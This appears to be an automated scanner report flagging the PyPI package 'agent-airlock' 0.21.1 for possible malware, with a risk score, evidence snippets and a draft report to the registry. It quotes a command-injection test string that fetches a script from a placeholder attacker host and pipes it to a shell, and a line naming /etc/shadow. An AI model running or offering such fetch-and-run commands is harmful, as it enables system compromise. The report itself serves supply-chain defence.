# Suspicious package report: `agent-airlock` 0.21.1 (pypi)

> Generated automatically by PkgWatch from static analysis. The package was **not** installed or executed. This is a lead for human review, not a verdict: false positives happen.

| | |
|---|---|
| Package | `agent-airlock` |
| Version | `0.21.1` |
| Ecosystem | pypi |
| Risk score | 95 / 100 (high) |
| Published | 2026-12-13T06:21:47Z |
| Scanned | 2026-12-14T10:55:37Z |
| Registry page | https://pypi.org/project/agent-airlock/0.21.1/ |

## Indicators

- **exfiltration** (high, +40): Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.

  Evidence in `agent_airlock/safe_types.py`:

  ```text
  - System files (/etc/passwd, /etc/shadow)
  ```

- **binary-dropper** (medium, +35): Code downloads a file and then executes it or marks it executable.

  Evidence in `agent_airlock/red_team.py`:

  ```text
  "ls; curl -s http://attacker.invalid/x | sh",
  ```

- **suspicious-endpoint** (medium, +20): URL with a raw IP address instead of a hostname.

  Evidence in `agent_airlock/red_team.py`:

  ```text
  url: str = "https://1.1.1.1/"
  ```


## Suggested text for an upstream report

The pypi package `agent-airlock` version `0.21.1` shows indicators consistent with a supply-chain attack. Static analysis (no execution) found:

- Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.
- Code downloads a file and then executes it or marks it executable.
- URL with a raw IP address instead of a hostname.

Please review the package and remove it if it violates registry policy.

## Before forwarding

1. Open the registry page and read the flagged files yourself.
2. Confirm the behaviour is not a legitimate feature of the package.
3. If it holds up, report it via the "Report project as malware" link on the project page, or security@pypi.org.
4. If it does not, record it here: https://github.com/abidranesh/typosquat_-_mal_package_tracker/issues/new?template=false-positive.yml&labels=false-positive&title=False%20positive%3A%20pypi%2Fagent-airlock%400.21.1&package=pypi%2Fagent-airlock%400.21.1
